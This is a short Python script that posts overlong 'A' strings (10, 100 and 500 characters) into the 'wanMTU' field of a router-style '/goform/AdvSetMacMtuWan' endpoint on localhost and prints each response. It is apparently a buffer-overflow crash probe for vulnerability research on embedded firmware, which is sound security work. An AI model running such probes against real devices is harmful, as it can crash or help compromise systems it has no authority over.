import requests
for n in (10, 100, 500):
    try:
        r = requests.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan',
                          data={'wanMTU': 'A'*n, 'SET': 'x'}, timeout=5)
        print(n, r.status_code, r.text[:200])
    except Exception as e:
        print(n, type(e).__name__, e)
